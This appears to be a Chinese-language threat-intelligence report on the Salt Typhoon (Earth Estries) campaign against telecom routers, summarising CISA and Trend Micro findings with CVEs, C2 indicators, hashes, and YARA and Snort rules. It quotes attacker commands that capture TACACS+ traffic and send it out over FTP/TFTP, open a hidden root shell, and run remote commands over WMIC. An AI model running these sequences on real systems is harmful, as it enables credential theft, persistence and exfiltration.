# [APT] Salt Typhoon（Earth Estries）电信骨干路由器改装与凭证窃取潜伏

* **攻击类型**：国家级 APT 基础设施深度渗透与长期潜伏（公网边界 N-day 漏洞利用 · 路由器配置与容器改装持久化 · 认证流量嗅探与横向枢转 · 多模块化后门部署）
* **活跃时间与地区**：2020 年起针对政府与 ISP 持续活动，2021 年起全球规模化行动（CISA IoC 覆盖 2021 年 8 月至 2025 年 6 月；趋势科技 Earth Estries 重点追踪 2023 年至 2024 年 10 月；CISA AA25-239A 于 2025 年 8 月 27 日发布并包含截至 2025 年 7 月的调查成果） · 波及美国、澳大利亚、加拿大、新西兰、英国、台湾地区及阿富汗、巴西、斯威士兰、印度、印尼、马来西亚、巴基斯坦、菲律宾、南非、泰国、越南等全球多地 · 趋势科技披露已成功攻陷逾 20 家组织（覆盖电信、科技、咨询、化工、交通、政府机构及非政府组织 NGO）
* **涉事软件与样本**：
  * 威胁行为体与关联实体：行业追踪名 `Salt Typhoon` / `Earth Estries` / `OPERATOR PANDA` / `RedMike` / `UNC5807` / `GhostEmperor` / `FamousSparrow` / `UNC2286`；CISA AA25-239A 披露其活动关联中国境内实体 `四川聚信和网络科技有限公司`、`北京寰宇天穹信息技术有限公司` 与 `四川智信锐捷网络科技有限公司`
  * 目标系统与利用漏洞：Cisco IOS / IOS XE / IOS XR / NX-OS 骨干与 PE/CE 路由器（`CVE-2023-20198`、`CVE-2023-20273`、`CVE-2018-0171`）、Ivanti Connect Secure / Policy Secure（`CVE-2023-46805` + `CVE-2024-21887`）、Palo Alto PAN-OS GlobalProtect（`CVE-2024-3400`）、Fortinet FortiClient EMS（`CVE-2023-48788`）、Sophos Firewall（`CVE-2022-3236`）、Microsoft Exchange ProxyLogon（`CVE-2021-26855`、`CVE-2021-26857`、`CVE-2021-26858`、`CVE-2021-27065`）
  * 恶意家族与工具集：`DEMODEX` Rootkit、`GHOSTSPIDER` 多模块后门（`core.dll`、`spider.dll`、`login.dll`、`loader.dll`、`client.dll`）、`SNAPPYBEE`（即 `Deed RAT`）、`MASOL RAT`（`Backdr-NQ`）、`SparrowDoor`、`CrowDoor`、`Cobalt Strike`、`STOWAWAY`、`frpc`、`NeoReGeorg`、`fscan`、`siet.py`、`TCLproxy.tcl`、`map.tcl`、`wodSSHServer`、定制 Golang SFTP 客户端（`cmd3`、`cmd1`、`new2`、`sft`）
  * 关键 C2 基础设施与域名：`23.81.41[.]166`、`165.154.227[.]192`、`103.91.64[.]214`、`158.247.222[.]165`、`103.159.133[.]251`、`103.159.133[.]205`、`141.255.164[.]98:2096`、`27.102.113[.]240`、`api.solveblemten[.]com`、`esh.hoovernamosong[.]com`、`vpn114240349.softether[.]net`、`pulseathermakf[.]com`、`www[.]infraredsen[.]com`、`imap[.]dateupdata[.]com`、`cloudlibraries[.]global[.]ssl[.]fastly[.]net`（完整 80 余个 IPv4/IPv6 指标见 AA25-239A Table 3）
  * 关键样本与证书哈希：
    * `cmd3` SFTP 客户端：SHA-256 `8b448f47e36909f3a921b4ff803cf3a61985d8a10f0fe594b405b92ed0fc21f1`（MD5 `eba9ae70d1b22de67b0eba160a6762d8`）
    * `cmd1` SFTP 客户端：SHA-256 `f2bbba1ea0f34b262f158ff31e00d39d89bbc471d04e8fca60a034cabe18e4f4`（MD5 `33e692f435d6cf3c637ba54836c63373`）
    * `new2` SFTP 客户端：SHA-256 `da692ea0b7f24e31696f8b4fe8a130dbbe3c7c15cea6bde24cccc1fb0a73ae9e`
    * `sft` SFTP 客户端：SHA-256 `a1abc3d11c16ae83b9a7cf62ebe6d144dfc5e19b579a99bad062a9d31cf30bfe`
    * `dash_board`（Linux 版 MASOL RAT）：SHA-256 `44ea2e85ea6cffba66f5928768c1ee401f3a6d6cd2a04e0d681d695f93cc5a1f`
    * `imfsbDll.dll`（SNAPPYBEE）：SHA-256 `6d64643c044fe534dbb2c1158409138fcded757e550c6f79eada15e69a7865bc`
    * `DgApi.dll`（SNAPPYBEE）：SHA-256 `25b9fdef3061c7dfea744830774ca0e289dba7c14be85f0d4695d382763b409b`
    * ShadowPad 关联 SSL 证书（`165.154.227[.]192`）：SHA-256 `2b5e7b17fc6e684ff026df3241af4a651fc2b55ca62f8f1f7e34ac8303db9a31`
    * GHOSTSPIDER TLS 证书（Campaign Alpha）：SHA-256 `b63c82fc37f0e9c586d07b96d70ff802d4b707ffb2d59146cf7d7bb922c52e7e`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：公网边界设备与服务漏洞利用（初始接入）

* **行为序列与强迫交互**：
  1. 攻击者依托自建 VPS 与先前攻陷的中间路由器构成中继网络（非公开僵尸网络），对暴露在公网的边缘网络设备、VPN 网关及服务器展开大规模并发扫描与已知 N-day 漏洞利用（截至公告发布尚未观测到 0-day 利用）。
  2. 在网络设备侧，重点利用 Cisco IOS XE Web 管理界面认证绕过 `CVE-2023-20198` 与提权命令注入 `CVE-2023-20273`（常以双重编码路径 `/%2577eb%2575i_%2577sma_Http` 等向 WSMA 接口发送配置请求创建 Privilege 15 高权账户）、Cisco Smart Install `CVE-2018-0171`、Palo Alto PAN-OS GlobalProtect `CVE-2024-3400` 及 Ivanti Connect Secure `CVE-2023-46805` + `CVE-2024-21887` 链。
  3. 在企业服务与电信供应商环境（Earth Estries），攻击者同步利用 Fortinet FortiClient EMS SQL 注入（`CVE-2023-48788`）、Sophos Firewall（`CVE-2022-3236`）及 Microsoft Exchange ProxyLogon 漏洞链获取服务器权限；甚至攻陷大型电信运营商的一级承包商与供应商网络，以此作为间接跳板。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：路由器配置改装、容器驻留与隧道隐蔽化

* **行为序列与强迫交互**：
  1. 攻陷骨干路由器或运营商边缘（PE）/ 客户边缘（CE）路由器后，攻击者修改访问控制列表（常见命名为 `access-list 20`，若被占用则用 `50` 或 `10`）放行控制端 IP，并开启非标准高位端口的 SSH（如 `22x22`、`xxx22`）与 HTTP/HTTPS 管理界面（如 `18xxx`），或向既有 SSH 服务追加授权公钥。
  2. 在 Cisco IOS XR（64 位 Wind River Linux 底座）设备上，启用默认关闭的内置 `sshd_operns` 服务以在 TCP `57722` 端口暴露底层宿主机 Linux Shell，创建本地账户（如 `cisco`）并写入 `/etc/sudoers` 或 `/etc/sudoers.d/` 提权至 root。
  3. 在支持虚拟化容器的 Cisco IOS XE / NX-OS 设备上启用 `Guest Shell` Linux 容器（LXC），在无常规 syslog 审计的容器内部运行 Python（如 `siet.py`）、`pip`/`yum` 工具及 `dohost`/`chvrf` 跨 VRF 执行主机命令，并部署 `STOWAWAY` 多跳代理与 `TCLproxy.tcl`/`map.tcl` 脚本。
  4. 建立 `GRE`、`mGRE` 或 `IPsec` 隧道以及 `SPAN`/`RSPAN`/`ERSPAN` 流量镜像，使部分操作在系统日志中显示为本地 IP 来源，同时清理本地日志或暂停日志外发以逃避检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：认证流量嗅探、凭据收割与跨网络横向枢转

* **行为序列与强迫交互**：
  1. 攻击者利用路由器原生数据包捕获功能（如 Cisco Embedded Packet Capture，命名常见 `mycap`、`tac.pcap`、`1.pcap`）专门监听 TCP 49 端口的 `TACACS+` 以及 `RADIUS` 认证流量。
  2. 若设备配置中以可逆弱混淆（Cisco Type 7）或弱哈希（Cisco Type 5 MD5）存储共享密钥与密码，攻击者结合配置转储离线解密捕获的 TACACS+ 报文体，直接收割高权限网络管理员凭据；此外还直接篡改路由器的 `TACACS+` 服务器指向至攻击者控制 IP，或降低 `AAA` 认证强度以拦截管理员登录尝试。
  3. 借助窃取的运维特权凭据、SNMP 团体字（`public`/`private`）及 `SNMPwalk`/`SNMP SET` 批量修改同团体设备，结合运营商与客户之间的受信任专网互联（provider-to-provider / provider-to-customer links）无障碍横向枢转至核心网与其他关联机构。
  4. 在 Windows/Linux 内网主机侧（Earth Estries Campaign Alpha & Beta），通过 `WMIC.exe` 与 `PSEXEC.exe` 投递并植入 `DEMODEX` Rootkit（利用控制流平坦化混淆）、`SNAPPYBEE`（`imfsbSvc.exe` + `imfsbDll.dll` / `DgApi.dll` 等 DLL 劫持）、`GHOSTSPIDER` 多模块 TLS 后门与 Linux 版 `MASOL RAT`，并结合 `frpc`、`NeoReGeorg`、`fscan` 扩展内网战果。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：长期通信窃密、数据打包与跨通道外泄

* **行为序列与强迫交互**：
  1. 在电信运营商与 ISP 核心网中，攻击者长期静默采集用户记录与元数据、通信内容、网络拓扑图、设备配置清单（含 MPLS 配置）、供应商列表及系统密码，为后续追踪全球目标人员通信与行踪提供情报支撑。
  2. 为隐藏外泄流量，攻击者滥用对等互联（peering connections）边界策略缺口，利用高流量代理或 NAT 池掩护独立外泄信道，通过 `GRE`/`MPLS`/`IPsec` 隧道以及内置 `FTP`/`TFTP`、自研 Golang SFTP 客户端（`cmd3`、`cmd1`、`new2`、`sft`）将加密压缩档案分批回传至境外暂存节点。
  3. 在趋势科技追踪的 `Campaign Alpha` 中，攻击者还从一家美国 NGO 窃取大量财务、人力资源、商业文档及涉及多个军事单位与联邦政府实体的数据，并一度在开放 8000 端口的 C2（`158.247.222[.]165`）上暴露；此外还部署或测试高权限后门持久化监听目标邮箱与运维主机以防调查行动暴露。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Cisco IOS XE PCAP 窃取 TACACS+ 流量与外传实测命令序列（CISA AA25-239A Table 1）**：
  ```text
  monitor capture mycap interface <interface-name> both
  monitor capture mycap match ipv4 protocol tcp any any eq 49
  monitor capture mycap buffer size 100
  monitor capture mycap start
  show monitor capture mycap buffer brief
  monitor capture mycap export bootflash:tac.pcap
  copy bootflash:tac.pcap ftp://<domain/service>:*@<IP>
  copy bootflash:tac.pcap tftp://<IP>/tac.pcap
  ```
* **Cisco IOS XR 宿主机 Linux 开启隐藏 SSH (`sshd_operns`, TCP/57722) 并提权命令（CISA AA25-239A Table 2）**：
  ```bash
  service sshd_operns start
  useradd cisco password cisco
  sudo vi /etc/sudoers
  chmod 4755 /usr/bin/sudo
  ```
* **Earth Estries 内网横向移动与 `DEMODEX` / `frpc` 执行命令（Trend Micro Table 3）**：
  ```cmd
  Powershell.exe -ex bypass c:\windows\assembly\onedrived.ps1 password@123
  WMIC.exe /node:<REDATED> /user:<REDATED> /password:<REDATED> process call create "cmd.exe /c expand c:/windows/debug/1.zip c:/windows/debug/notepadup.exe
  cmd.exe /c ping 165.154.227.192 -n 1 > c:\Windows\debug\info.
  cmd.exe /c c:/windows/debug/win32up.exe -c c:/windows/debug/sql.toml
  cmd.exe /c wevtutil qe security /format:text /q:\"Event[System[(EventID=4624)]\" > c:\windows\debug\info.log
  C:\Windows\assembly\ps.exe /accepteula \\<REDATED> -u <REDATED> -p <REDATED> -s cmd /c c:\Windows\assembly\1.bat
  ```
* **`GHOSTSPIDER` 多模块协议与内存反射加载机制（Trend Micro）**：
  * 第一阶段 Stager 通过 `regsvr32.exe` 将带硬编码主机名校验的 DLL（导出名 `core.dll` 或 `spider.dll`）注册为服务；HTTP 请求 Cookie 中的 `phpsessid` 由 CRC32/CRC64 与 UUID4 计算得出，内存加载 `login.dll` 采集端点信息。
  * Beacon Loader 通过合法程序与恶意 `loader.dll` 进行 DLL 搜索顺序劫持并由计划任务拉起，在内存中解密运行 `.NET` 载荷 `client.dll`；解密后的响应报文采用 `|` 分隔：
    ```text
    =|did=96A52F5C1F2C2C67|wid=13CF3E8E0E5580EB|act=2|tt=41003562|<f
    ```
  * 支持命令码：`1 (upload)` 加载委托（含 `Open`/`Close`/`Write` 方法）、`2 (create)` 调用 `Open`、`3 (normal)` 调用 `Write`、`4 (close)` 卸载委托、`5 (heartbeat)` 心跳、`6 (update)` 更新休眠间隔。
  * 另有 `SNAPPYBEE` 解密后 Shellcode 模块头魔数为 `0xDEED4554`（Main/Root 模块 ID `0x20`），新版 `DEMODEX` 改用 CAB 打包注册表加密配置与 Shellcode 并在安装后自删 CAB 以破坏离线取证。
* **CISA 官方披露 YARA 与 Snort 检测规则（AA25-239A）**：
  ```yara
  rule SALT_TYPHOON_CMD1_SFTP_CLIENT {
    meta:
      description = "Detects the Salt Typhoon Cmd1 SFTP client. Rule is meant for threat hunting."
    strings:
      $s1 = "monitor capture CAP"
      $s2 = "export ftp://%s:%s@%s%s"
      $s3 = "main.CapExport"
      $s4 = "main.SftpDownload"
      $s5 = ".(*SSHClient).CommandShell"
      $aes = "aes.decryptBlockGo"
      $buildpath = "C:/work/sync_v1/cmd/cmd1/main.go"
    condition:
      (uint32(0) == 0x464c457f or (uint16(0) == 0x5A4D and uint32(uint32(0x3C)) == 0x00004550) or ((uint32(0) == 0xcafebabe) or (uint32(0) == 0xfeedface) or (uint32(0) == 0xfeedfacf) or (uint32(0) == 0xbebafeca) or (uint32(0) == 0xcefaedfe) or (uint32(0) == 0xcffaedfe))) and 5 of them
  }

  rule SALT_TYPHOON_NEW2_SFTP_CLIENT {
    meta:
      description = "Detects the Salt Typhoon New2 SFTP client. Rule is meant for threat hunting."
    strings:
      $set_1_1 = "invoke_shell"
      $set_1_2 = "execute_commands"
      $set_1_3 = "cmd_file"
      $set_1_4 = "stop_event"
      $set_1_5 = "decrypt_message"
      $set_2_1 = "COMMANDS_FILE"
      $set_2_2 = "RUN_TIME"
      $set_2_3 = "LOG_FILE"
      $set_2_4 = "ENCRYPTION_PASSWORD"
      $set_2_5 = "FIREWALL_ADDRESS"
      $set_3_1 = "commands.log"
      $set_3_2 = "Executing command: {}"
      $set_3_3 = "Connecting to: {}"
      $set_3_4 = "Network sniffer script."
      $set_3_5 = "tar -czvf - {0} | openssl des3 -salt -k password -out {0}.tar.gz"
      $set_required = { 00 70 61 72 61 6D 69 6B 6F }
    condition:
      $set_required and 4 of ($set_1_*) and 4 of ($set_2_*) and 4 of ($set_3_*)
  }
  ```
  ```text
  alert tcp any any -> any $HTTP_PORTS (msg:"Potential CVE-2023-20198 exploit attempt - HTTP Request to Add Privilege 15 User Detected"; content:"POST"; http_method; pcre:"/(webui_wsma|%2577ebui_wsma|%2577eb%2575i_%2577sma)/i"; http_uri; content:"<request xmlns=\"urn:cisco:wsma-config\" correlator=\"execl\">"; http_client_body; content:"<configApply details=\"all\">"; http_client_body; content:"<config-data>"; http_client_body; content:"<cli-config-data-block>"; http_client_body; content:"username"; http_client_body; content:"privilege 15"; http_client_body; content:"secret"; http_client_body; sid:1000003; rev:1;)
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Countering Chinese State-Sponsored Actors Compromise of Networks Worldwide - CISA AA25-239A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa25-239a)
  * [Game of Emperor: Unveiling Long Term Earth Estries Cyber Intrusions - Trend Micro](https://www.trendmicro.com/en/research/24/k/earth-estries.html)
